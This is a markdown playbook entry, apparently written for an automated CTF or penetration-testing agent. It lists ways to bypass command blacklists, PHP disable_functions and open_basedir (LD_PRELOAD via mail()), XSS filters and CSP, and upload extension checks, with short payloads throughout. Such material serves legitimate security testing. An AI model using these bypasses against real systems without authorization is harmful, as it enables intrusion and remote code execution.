---
id: evasion/filter-bypass
title: Application Filter, disable_functions & CSP Bypass
domain: evasion
tags: [filter, bypass, disable-functions, open-basedir, php, xss, csp, command, blacklist, regex, sandbox]
triggers: [filter, blacklist, blocked, disabled, disable_functions, open_basedir, csp, xss, sanitize, regex, escape]
summary: Bypass application-level command/keyword blacklists, PHP disable_functions/open_basedir, XSS filters/CSP, and file-extension checks.
---
# Application Filter, disable_functions & CSP Bypass

## 1. Characterize the Filter
- Send a baseline payload and a single-token variant; note exact error/block message (app vs WAF).
- Test which characters are removed vs rejected: `' " ; | & $ ( ) { } < > \ / space newline`.
- Test whether input is URL-decoded once/twice, lowercased, regex-replaced, or length-limited.
- Check for `disable_functions`/`open_basedir` via LFI/phpinfo/error messages.

## 2. Command Blacklist Bypass (PHP/Shell)
- Space alternatives: `${IFS}`, `$IFS$9`, `%09`, `%0a`, `{cat,/flag}`, `<` redirection (`cat</flag`), `$'\x20'`.
- Keyword alternatives: wildcards (`/???/??t` for `cat`), quoting (`c'a't`, `c"a"t`), backslash (`c\at`), `printf`/`echo` + `base64 -d | sh`, `$@`, `$*`.
- `cat` replacement: `tac`, `head`, `tail`, `sed -n '1p'`, `awk`, `grep .`, `dd if=/flag`, `base64 /flag`, `xxd /flag`, `od -c /flag`, `strings`.
- Shell alternatives: `sh -c`, `bash -c`, `dash -c`, `perl -e 'system(...)'`, `python3 -c 'import os;os.system(...)'`, `php -r 'system(...)'`, `ruby -e`.
- If semicolon blocked: newline (`%0a`), `&&`, `||`, pipe, `$()`.
- If `system` blocked in PHP: `shell_exec`, `passthru`, `popen`, `proc_open`, `pcntl_exec`, backticks; if all disabled, use `putenv`+`LD_PRELOAD`, `mail()` sendmail_path, `imap_open`, or `include` a PHP file you uploaded.

## 3. PHP disable_functions / open_basedir
- Read source/phpinfo to list disabled functions and open_basedir paths.
- If `open_basedir` restricts paths, check whether `glob://`, `DirectoryIterator`, `ini_set('open_basedir','..')` (older PHP), `chdir` + relative paths, or symlinks bypass it.
- `disable_functions` bypass techniques:
  - `putenv("LD_PRELOAD=/tmp/evil.so")` + trigger `mail()`/`error_log()`/`mb_send_mail()` (needs `mail`/`error_log` not disabled and gcc to build .so; check `which gcc`).
  - `iconv`/`imap_open`/`curl`/`ffi` (PHP 7.4 FFI if enabled).
  - `auto_prepend_file` via `ini_set` only if allowed.
- Use `php://filter` to read source and find exact disabled list (`/proc/self/maps` via LFI if needed).

## 4. XSS Filters & CSP Bypass
- Context-aware payloads: HTML body (`<img src=x onerror=...>`), attribute (`" onmouseover="...`), JS string (`';alert(1);//`), URL (`javascript:...`), template (`{{...}}`).
- Encoding: HTML entities (`&#x3c;`, `&lt;`), JS escapes (`\u003c`, `\x3c`), Unicode, mixed case, null bytes.
- Tag/event alternatives: `<svg onload=...>`, `<details open ontoggle=...>`, `<body onpageshow=...>`, `<video><source onerror=...>`, `<iframe srcdoc=...>`.
- CSP bypass: check header (`Content-Security-Policy`), find allowed script sources (CDNs with JSONP/angular libraries), `unsafe-inline`/`nonce` reuse, base-uri injection, dangling markup, `script-src 'self'` + uploaded JS file.
- DOM XSS: trace `location.hash`/`postMessage`/`innerHTML` sinks in JS bundles.

## 5. File Extension / Content Filters
- Extension: `.phtml`, `.php5`, `.php.jpg`, `.phar`, trailing dot/space, `%00`, double extension, case (`.PhP`).
- Content: prepend magic bytes (`GIF89a`, PNG header), polyglot (JPEG+PHP), EXIF comment, zip with PHP.
- Server config: `.htaccess` `AddType`, `.user.ini` `auto_prepend_file`, `web.config`.
- Path: `..%2f`, `....//`, Unicode slash, symlink.

## 6. Verification & Logging
- Confirm code execution with a unique marker (`echo WITCHTRIAL_OK_<rand>`), not just absence of error.
- Record exact bypass payload and context in `facts.jsonl`; reuse for similar endpoints in later epochs.

## Pitfalls
- Don't brute-force thousands of XSS payloads; analyze context and filter regex first.
- `disable_functions` is often paired with `open_basedir` and `disable_classes`; read phpinfo/source before attempting bypasses.
- Some filters are on the WAF layer (see `evasion/waf-bypass`), not app layer; responses differ.
